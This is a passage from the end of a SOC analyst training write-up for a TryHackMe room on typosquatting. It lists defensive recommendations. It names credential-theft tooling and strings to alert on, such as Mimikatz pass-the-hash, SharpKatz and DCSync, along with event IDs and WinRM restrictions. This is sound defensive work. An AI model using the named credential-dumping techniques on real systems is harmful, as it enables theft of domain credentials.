8. **Alert on credential tooling** — Mimikatz `sekurlsa::pth`, `Invoke-SharpKatz` / `dcsync` strings in PowerShell logs, and `net users ... <password>` in a command line.
9. **Alert on DCSync** — replication requests from non-DC hosts (Security event `4662` on the domain controller).
10. **Restrict WinRM** — remote PowerShell (`wsmprovhost.exe`) between workstations should be blocked.
11. **Keep passwords out of command lines** — `itadmin`'s password was visible in plaintext in a process command line; use managed credentials and enable PowerShell script block logging and process command-line auditing.
12. **User awareness** — developers and admins should check the URL before downloading a tool, especially one shown as an ad.

---

*Writeup produced as part of SOC Analyst training — TryHackMe: Hunt Me II: Typo Squatters*